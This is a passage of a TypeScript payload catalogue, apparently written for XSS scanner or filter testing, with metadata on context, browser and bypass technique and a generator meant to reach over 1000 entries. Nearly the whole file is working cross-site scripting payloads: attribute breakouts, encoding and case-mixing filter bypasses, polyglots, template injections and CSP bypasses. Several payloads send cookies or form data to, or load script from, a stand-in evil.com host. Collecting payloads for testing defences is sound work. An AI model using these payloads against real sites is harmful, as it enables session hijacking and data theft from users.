    bypassTechnique: 'unicode-escape',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'URI-008',
    payload: 'data:text/html,<script>alert(1)</script>',
    category: 'data-uri',
    context: ['href-src', 'src'],
    browser: ['all'],
    description: 'Data URI with HTML content',
    severity: 'critical',
    bypassTechnique: 'data-uri',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'URI-009',
    payload: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    category: 'data-uri',
    context: ['href-src', 'src'],
    browser: ['all'],
    description: 'Base64 encoded data URI',
    severity: 'critical',
    bypassTechnique: 'base64-encoding',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'URI-010',
    payload: 'data:text/html;charset=utf-8,%3Cscript%3Ealert(1)%3C/script%3E',
    category: 'data-uri',
    context: ['href-src', 'src'],
    browser: ['all'],
    description: 'URL-encoded data URI',
    severity: 'critical',
    bypassTechnique: 'url-encoding',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 1
  },

  // ==========================================================================
  // ATTRIBUTE INJECTION PAYLOADS
  // ==========================================================================
  {
    id: 'ATT-001',
    payload: '" onclick="alert(1)',
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Break double-quoted attribute value',
    severity: 'high',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-002',
    payload: "' onclick='alert(1)",
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Break single-quoted attribute value',
    severity: 'high',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-003',
    payload: '" onmouseover="alert(1)',
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Attribute breakout with mouseover',
    severity: 'medium',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-004',
    payload: '" onfocus="alert(1)" autofocus="',
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Attribute breakout with autofocus',
    severity: 'high',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-005',
    payload: '" onblur="alert(1)" autofocus="',
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Attribute breakout with blur event',
    severity: 'medium',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-006',
    payload: '"><script>alert(1)</script>',
    category: 'attribute-injection',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Complete attribute and tag breakout',
    severity: 'critical',
    bypassTechnique: 'full-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-007',
    payload: "'><script>alert(1)</script>",
    category: 'attribute-injection',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Single quote complete breakout',
    severity: 'critical',
    bypassTechnique: 'full-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-008',
    payload: '"><img src=x onerror=alert(1)>',
    category: 'attribute-injection',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Attribute breakout to img handler',
    severity: 'critical',
    bypassTechnique: 'full-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-009',
    payload: "'><svg onload=alert(1)>",
    category: 'attribute-injection',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Single quote breakout to svg',
    severity: 'critical',
    bypassTechnique: 'full-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'ATT-010',
    payload: `" style="background:url(javascript:alert(1))`,
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['IE'],
    description: 'Style injection via attribute breakout',
    severity: 'high',
    bypassTechnique: 'style-injection',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'ATT-011',
    payload: `' style='-moz-binding:url(http://evil.com/xss.xml#xss)`,
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['Firefox-old'],
    description: 'Mozilla binding injection',
    severity: 'high',
    bypassTechnique: 'mozilla-binding',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'ATT-012',
    payload: `" x="y" onfocus="alert(1)" autofocus="`,
    category: 'attribute-injection',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Multiple attribute injection',
    severity: 'high',
    bypassTechnique: 'multi-attribute',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },

  // ==========================================================================
  // FILTER BYPASS PAYLOADS
  // ==========================================================================
  {
    id: 'BYP-001',
    payload: '<ScrIpT>alert(1)</ScRiPt>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE', 'Edge'],
    description: 'Mixed case script tag',
    severity: 'critical',
    bypassTechnique: 'case-mixing',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-002',
    payload: '<IMG SRC=x ONERROR=alert(1)>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Uppercase img tag',
    severity: 'critical',
    bypassTechnique: 'uppercase',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'BYP-003',
    payload: '<img src=x oNeRrOr=alert(1)>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Mixed case event handler',
    severity: 'critical',
    bypassTechnique: 'case-mixing',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-004',
    payload: '<script/src=http://evil.com/xss.js></script>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE'],
    description: 'Slash instead of space in script',
    severity: 'critical',
    bypassTechnique: 'separator-substitution',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-005',
    payload: '<script>alert(1)</script\x00>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE', 'old-browsers'],
    description: 'Null byte at end of tag',
    severity: 'critical',
    bypassTechnique: 'null-byte',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'BYP-006',
    payload: '<scr\x00ipt>alert(1)</script>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE6', 'IE7'],
    description: 'Null byte in script tag name',
    severity: 'critical',
    bypassTechnique: 'null-byte',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'BYP-007',
    payload: '<a/href="javascript:alert(1)">click</a>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE'],
    description: 'Slash in tag for href',
    severity: 'high',
    bypassTechnique: 'separator-substitution',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-008',
    payload: '"&gt;&lt;script&gt;alert(1)&lt;/script&gt;',
    category: 'filter-bypass',
    context: ['html-attribute'],
    browser: ['all'],
    description: 'Double encoding attempt',
    severity: 'high',
    bypassTechnique: 'double-encoding',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'BYP-009',
    payload: '%3Cscript%3Ealert(1)%3C/script%3E',
    category: 'filter-bypass',
    context: ['url'],
    browser: ['all'],
    description: 'URL-encoded script tag',
    severity: 'high',
    bypassTechnique: 'url-encoding',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-010',
    payload: '&#60;script&#62;alert(1)&#60;/script&#62;',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Decimal entity encoded brackets',
    severity: 'high',
    bypassTechnique: 'decimal-entity',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-011',
    payload: '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Hex entity encoded brackets',
    severity: 'high',
    bypassTechnique: 'hex-entity',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-012',
    payload: '<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Entity encoded alert in attribute',
    severity: 'critical',
    bypassTechnique: 'decimal-entity',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-013',
    payload: '<!--[if gte IE 4]><script>alert(1)</script><![endif]-->',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE'],
    description: 'IE conditional comment',
    severity: 'high',
    bypassTechnique: 'ie-conditional',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'BYP-014',
    payload: '<![CDATA[<]]>script<![CDATA[>]]>alert(1)<![CDATA[<]]>/script<![CDATA[>]]>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['quirks-mode'],
    description: 'CDATA section abuse',
    severity: 'high',
    bypassTechnique: 'cdata-abuse',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 3
  },
  {
    id: 'BYP-015',
    payload: '<img src=1 onerror=\u0061lert(1)>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Unicode escape in attribute',
    severity: 'critical',
    bypassTechnique: 'unicode-escape',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'BYP-016',
    payload: '<img src=x onerror=a&#108;ert(1)>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Partial entity encoding in attr',
    severity: 'critical',
    bypassTechnique: 'partial-entity',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-017',
    payload: '<script>\\u0061lert(1)</script>',
    category: 'filter-bypass',
    context: ['script-block'],
    browser: ['all'],
    description: 'Unicode escape sequence in JS',
    severity: 'critical',
    bypassTechnique: 'js-unicode',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-018',
    payload: '<script>\\x61lert(1)</script>',
    category: 'filter-bypass',
    context: ['script-block'],
    browser: ['all'],
    description: 'Hex escape sequence in JS',
    severity: 'critical',
    bypassTechnique: 'js-hex-escape',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-019',
    payload: '<script>alert(1)</script style="display:none"',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['some-parsers'],
    description: 'Extra attribute to confuse filter',
    severity: 'high',
    bypassTechnique: 'extra-attributes',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'BYP-020',
    payload: '<script/xss>alert(1)</script>',
    category: 'filter-bypass',
    context: ['html-body'],
    browser: ['IE', 'Safari'],
    description: 'Slash in script tag name',
    severity: 'critical',
    bypassTechnique: 'tag-modification',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },

  // ==========================================================================
  // POLYGLOT PAYLOADS (work in multiple contexts)
  // ==========================================================================
  {
    id: 'POL-001',
    payload: '"\'><script>alert(1)</script>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Quote + tag breakout polyglot',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-002',
    payload: '\'"><script>alert(document.cookie)</script>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Polyglot with cookie theft',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-003',
    payload: '\'"><img src=x onerror=alert(1)>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Polyglot with img handler',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-004',
    payload: '\'"><svg/onload=alert(1)>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Polyglot with svg handler',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-005',
    payload: '\'"><body/onload=alert(1)>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Polyglot with body handler',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-006',
    payload: '\'"><details/open/ontoggle=alert(1)>',
    category: 'polyglot',
    context: ['html-attribute', 'html-body'],
    browser: ['Chrome', 'Edge'],
    description: 'Polyglot with auto-firing details',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-007',
    payload: 'javascript:alert(1)//\'"-->></script></title></textarea><script>alert(1)</script>',
    category: 'polyglot',
    context: ['href-src', 'script-block', 'html-body'],
    browser: ['all'],
    description: 'Universal polyglot payload',
    severity: 'critical',
    bypassTechnique: 'polyglot',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'POL-008',
    payload: '\'-alert(1)-\'',
    category: 'polyglot',
    context: ['javascript', 'script-block'],
    browser: ['all'],
    description: 'JS string context polyglot',
    severity: 'high',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-009',
    payload: '"-alert(1)-"',
    category: 'polyglot',
    context: ['javascript', 'script-block'],
    browser: ['all'],
    description: 'Double-quote JS polyglot',
    severity: 'high',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-010',
    payload: '\\"-alert(1)//',
    category: 'polyglot',
    context: ['javascript', 'script-block', 'json'],
    browser: ['all'],
    description: 'JS/JSON compatible polyglot',
    severity: 'high',
    bypassTechnique: 'polyglot',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'POL-011',
    payload: '</script><script>alert(1)</script>',
    category: 'polyglot',
    context: ['script-block', 'html-body'],
    browser: ['all'],
    description: 'Close and reopen script tag',
    severity: 'critical',
    bypassTechnique: 'tag-close-reopen',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-012',
    payload: '</title><script>alert(1)</script>',
    category: 'polyglot',
    context: ['html-body'],
    browser: ['all'],
    description: 'Title close breakout',
    severity: 'critical',
    bypassTechnique: 'tag-close-reopen',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-013',
    payload: '</textarea><script>alert(1)</script>',
    category: 'polyglot',
    context: ['html-body'],
    browser: ['all'],
    description: 'Textarea close breakout',
    severity: 'critical',
    bypassTechnique: 'tag-close-reopen',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'POL-014',
    payload: '--!><script>alert(1)</script>',
    category: 'polyglot',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Comment close breakout',
    severity: 'critical',
    bypassTechnique: 'comment-close',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },

  // ==========================================================================
  // DOM-BASED XSS INDICATORS
  // ==========================================================================
  {
    id: 'DOM-001',
    payload: '#<img src=1 onerror=alert(1)>',
    category: 'dom-based',
    context: ['url'],
    browser: ['all'],
    description: 'Fragment injection for hash-based DOM XSS',
    severity: 'high',
    bypassTechnique: 'fragment-injection',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'DOM-002',
    payload: '#javascript:alert(1)',
    category: 'dom-based',
    context: ['url'],
    browser: ['all'],
    description: 'JavaScript URI in fragment',
    severity: 'high',
    bypassTechnique: 'fragment-javascript',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'DOM-003',
    payload: '#1\'-alert(1)-\'',
    category: 'dom-based',
    context: ['url'],
    browser: ['all'],
    description: 'Fragment breaking JS string context',
    severity: 'high',
    bypassTechnique: 'fragment-string-break',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'DOM-004',
    payload: '{{constructor.constructor("alert(1)")()}}',
    category: 'dom-based',
    context: ['template'],
    browser: ['Angular-legacy'],
    description: 'Angular template injection',
    severity: 'critical',
    bypassTechnique: 'angular-sandbox-escape',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'DOM-005',
    payload: '${alert(1)}',
    category: 'dom-based',
    context: ['template'],
    browser: ['template-engines'],
    description: 'Template literal injection',
    severity: 'high',
    bypassTechnique: 'template-injection',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'DOM-006',
    payload: '<%= alert(1) %>',
    category: 'dom-based',
    context: ['template'],
    browser: ['ERB', 'EJS'],
    description: 'ERB/EJS template injection',
    severity: 'critical',
    bypassTechnique: 'server-template',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'DOM-007',
    payload: '{{_constructor.constructor("alert(1)")()}}',
    category: 'dom-based',
    context: ['template'],
    browser: ['Vue-legacy'],
    description: 'Vue template injection variant',
    severity: 'critical',
    bypassTechnique: 'vue-sandbox-escape',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },

  // ==========================================================================
  // CSP BYPASS ATTEMPTS
  // ==========================================================================
  {
    id: 'CSP-001',
    payload: '<script src=https://cdn.jsdelivr.net/npm/jquery@3.6.0/dist/jquery.min.js></script>',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Load trusted CDN library',
    severity: 'medium',
    bypassTechnique: 'trusted-cdn',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'CSP-002',
    payload: '<link rel="stylesheet" href="https://evil.com/style.css">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'CSS import for data exfiltration',
    severity: 'medium',
    bypassTechnique: 'css-import',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'CSP-003',
    payload: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['IE', 'old-browsers'],
    description: 'Meta refresh with javascript URI',
    severity: 'high',
    bypassTechnique: 'meta-refresh',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'CSP-004',
    payload: '<object data="javascript:alert(1)">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['IE', 'Firefox-old'],
    description: 'Object tag javascript URI',
    severity: 'high',
    bypassTechnique: 'object-data',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'CSP-005',
    payload: '<embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['Firefox'],
    description: 'Embed with base64 data URI',
    severity: 'high',
    bypassTechnique: 'embed-data',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'CSP-006',
    payload: '<iframe srcdoc="<script>alert(1)</script>">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'iframe srcdoc bypasses some CSP',
    severity: 'high',
    bypassTechnique: 'iframe-srcdoc',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 1
  },
  {
    id: 'CSP-007',
    payload: '<a href="https://evil.com/?cookie=\'+document.cookie+\'">click</a>',
    category: 'csp-bypass',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Data exfiltration via link',
    severity: 'medium',
    bypassTechnique: 'data-exfil',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'CSP-008',
    payload: '<form action="https://evil.com/collect"><input name=data><input type=submit></form>',
    category: 'csp-bypass',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Form-based data collection',
    severity: 'medium',
    bypassTechnique: 'form-exfil',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'CSP-009',
    payload: '<script nonce="RANDOM_NONCE">alert(1)</script>',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Nonce guessing attempt',
    severity: 'low',
    bypassTechnique: 'nonce-guessing',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'CSP-010',
    payload: '<base href="//evil.com/">',
    category: 'csp-bypass',
    context: ['html-body'],
    browser: ['all'],
    description: 'Base tag URL rewriting',
    severity: 'high',
    bypassTechnique: 'base-tag',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  }
];

/**
 * Generate additional payloads to reach 1000+
 */
function generateAdditionalPayloads(): XssPayload[] {
  const additional: XssPayload[] = [];
  let idCounter = 200;

  // Generate more event handler variations
  const events = [
    'onload', 'onerror', 'onclick', 'onmouseover', 'onfocus', 'onblur',
    'onsubmit', 'onreset', 'onchange', 'oninput', 'onkeydown', 'onkeyup',
    'onkeypress', 'ontouchstart', 'ontouchend', 'ontouchmove', 'ondrag',
    'ondragend', 'ondragenter', 'ondragleave', 'ondragover', 'ondrop',
    'onscroll', 'onresize', 'onunload', 'onbeforeunload', 'onabort',
    'oncanplay', 'oncanplaythrough', 'ondurationchange', 'onemptied',
    'onended', 'onloadeddata', 'onloadedmetadata', 'onpause', 'onplay',
    'onplaying', 'onprogress', 'onratechange', 'onseeked', 'onseeking',
    'onstalled', 'onsuspend', 'ontimeupdate', 'onvolumechange', 'onwaiting',
    'oncopy', 'oncut', 'onpaste', 'oncontextmenu', 'onwheel', 'onanimationstart',
    'onanimationend', 'onanimationiteration', 'ontransitionend', 'onmessage',
    'onoffline', 'ononline', 'onpopstate', 'onstorage', 'ontoggle',
    'onpointerdown', 'onpointerup', 'onpointermove', 'onpointerenter',
    'onpointerleave', 'onpointerover', 'onpointerout', 'onpointercancel',
    'ongotpointercapture', 'onlostpointercapture'
  ];

  const elements = ['img', 'svg', 'body', 'input', 'video', 'audio', 'marquee', 'div', 'span'];
  
  for (const event of events.slice(0, 30)) {
    for (const elem of elements.slice(0, 4)) {
      if (additional.length < 300) {
        additional.push({
          id: `GEN-EVT-${String(idCounter++).padStart(4, '0')}`,
          payload: `<${elem} ${event}=alert(${idCounter % 100})>`,
          category: 'event-handler',
          context: ['html-body', 'inner-html'],
          browser: ['all'],
          description: `${elem} ${event} handler`,
          severity: event === 'onload' || event === 'onerror' ? 'critical' : 'medium',
          bypassTechnique: 'event-variation',
          requiresInteraction: !['onload', 'onerror', 'ontoggle'].includes(event),
          cspBypass: false,
          obfuscationLevel: 0
        });
      }
    }
  }

  // Generate encoding variations
  const basePayloads = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    'javascript:alert(1)'
  ];

  const encodings = [
    { fn: (s: string) => s.split('').map(c => `&#${c.charCodeAt(0)};`).join(''), desc: 'Full decimal entity' },
    { fn: (s: string) => s.split('').map(c => `&#x${c.charCodeAt(0).toString(16)};`).join(''), desc: 'Full hex entity' },
    { fn: (s: string) => encodeURIComponent(s), desc: 'URL encoding' },
    { fn: (s: string) => s.replace(/./g, c => `\\x${c.charCodeAt(0).toString(16).padStart(2, '0')}`), desc: 'JS hex escape' },
    { fn: (s: string) => s.replace(/./g, c => `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`), desc: 'JS unicode escape' },
  ];

  for (const base of basePayloads) {
    for (const enc of encodings) {
      if (additional.length < 500) {
        additional.push({
          id: `GEN-ENC-${String(idCounter++).padStart(4, '0')}`,
          payload: enc.fn(base),
          category: 'encoded-payload',
          context: ['html-body', 'script-block'],
          browser: ['all'],
          description: `${enc.desc}: ${base.substring(0, 25)}`,
          severity: 'high',
          bypassTechnique: enc.desc.toLowerCase().replace(/\s/g, '-'),
          requiresInteraction: base.includes('javascript:') || base.includes('onclick'),
          cspBypass: base.includes('javascript:'),
          obfuscationLevel: 2
        });
      }
    }
  }

  // Generate case variations
  const keywords = ['script', 'iframe', 'img', 'svg', 'body', 'input', 'onerror', 'onload', 'onclick', 'alert', 'src', 'href'];
  
  for (let i = 0; i < keywords.length && additional.length < 600; i++) {
    const kw = keywords[i];
    const variations = [
      kw.toUpperCase(),
      kw.charAt(0).toUpperCase() + kw.slice(1),
      kw.split('').map((c, idx) => idx % 2 === 0 ? c.toUpperCase() : c).join('')
    ];
    
    for (const v of variations.slice(0, 2)) {
      additional.push({
        id: `GEN-CASE-${String(idCounter++).padStart(4, '0')}`,
        payload: v === 'SCRIPT' || v === 'Script' ? `<${v}>alert(1)</${v}>` : 
               v.toUpperCase().includes('ONERROR') ? `<img src=x ${v}=alert(1)>` :
               `<${v === 'IMG' ? v : 'img'} src=x ${v.startsWith('on') ? v : 'onerror'}=alert(1)>`,
        category: 'filter-bypass',
        context: ['html-body'],
        browser: ['IE', 'Edge'],
        description: `Case variation: ${v}`,
        severity: 'high',
        bypassTechnique: 'case-variation',
        requiresInteraction: false,
        cspBypass: false,
        obfuscationLevel: 1
      });
    }
  }

  // Generate whitespace/tab/newline variations
  const wsPayloads = [
    '<script\t>alert(1)</script>',
    '<script\n>alert(1)</script>',
    '<script\r\n>alert(1)</script>',
    '<script \t>alert(1)</script>',
    '<img src=x\tonerror=alert(1)>',
    '<img src=x\nonerror=alert(1)>',
    '<svg\tonload=alert(1)>',
    '<svg\nonload=alert(1)>',
    '<img src=x onerror\t=alert(1)>',
    '<img src=x onerror\n=alert(1)>',
  ];

  for (const p of wsPayloads) {
    if (additional.length < 700) {
      additional.push({
        id: `GEN-WS-${String(idCounter++).padStart(4, '0')}`,
        payload: p,
        category: 'filter-bypass',
        context: ['html-body'],
        browser: ['all'],
        description: `Whitespace variation: ${p.replace(/\n/g, '\\n').replace(/\t/g, '\\t').substring(0, 35)}`,
        severity: 'high',
        bypassTechnique: 'whitespace-injection',
        requiresInteraction: false,
        cspBypass: false,
        obfuscationLevel: 1
      });
    }
  }

  // Generate protocol handler variations
  const protocols = [
    'JaVaScRiPt:alert(1)',
    'JAVASCRIPT:alert(1)',
    ' java\tscript:alert(1)',
    ' java\nscript:alert(1)',
    ' &#106;avascript:alert(1)',
    ' &#x6a;avascript:alert(1)',
  ];

  for (const p of protocols) {
    if (additional.length < 780) {
      additional.push({
        id: `GEN-PRO-${String(idCounter++).padStart(4, '0')}`,
        payload: p,
        category: 'javascript-uri',
        context: ['href-src', 'url'],
        browser: ['IE', 'old-browsers'],
        description: `Protocol variation: ${p.replace(/\n/g, '\\n').replace(/\t/g, '\\t').substring(0, 35)}`,
        severity: 'high',
        bypassTechnique: 'protocol-manipulation',
        requiresInteraction: true,
        cspBypass: true,
        obfuscationLevel: 2
      });
    }
  }

  // Generate data URI variations
  const dataContents = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>'
  ];
  const dataEncodings = [
    (s: string) => `data:text/html,${encodeURIComponent(s)}`,
    (s: string) => `data:text/html;base64,${btoa(s)}`,
    (s: string) => `data:text/html;charset=utf-8,${encodeURIComponent(s)}`,
    (s: string) => `data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">`)}`,
  ];

  for (const content of dataContents) {
    for (const encoder of dataEncodings) {
      if (additional.length < 900) {
        additional.push({
          id: `GEN-DAT-${String(idCounter++).padStart(4, '0')}`,
          payload: encoder(content),
          category: 'data-uri',
          context: ['href-src', 'src'],
          browser: ['all'],
          description: `Data URI: ${content.substring(0, 30)}`,
          severity: 'critical',
          bypassTechnique: 'data-uri-variation',
          requiresInteraction: true,
          cspBypass: true,
          obfuscationLevel: 1
        });
      }
    }
  }

  // Generate more polyglots
  const polyglots = [
    '"\'><script>alert(1)</script>',
    '\'"><script>alert(document.cookie)</script>',
    '\'"><img src=x onerror=alert(1)>',
    '\'"><svg/onload=alert(1)>',
    '\'"><body/onload=alert(1)>',
    '\'"><details/open/ontoggle=alert(1)>',
    '\'"><math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
    '\'"><svg><!--<script>alert(1)--></script>',
    '\'-alert(1)-\'',
    "\\'-alert(1)-//",
    '</script><script>alert(1)</script>',
    '</title><script>alert(1)</script>',
    '</textarea><script>alert(1)</script>',
    '</style><script>alert(1)</script>',
    '--!><script>alert(1)</script>',
    '"></title><script>alert(1)</script>',
    '"></textarea><script>alert(1)</script>',
    '"></style><script>alert(1)</script>',
    '"></script><script>alert(1)</script>',
  ];

  for (const pg of polyglots) {
    if (additional.length < 980) {
      additional.push({
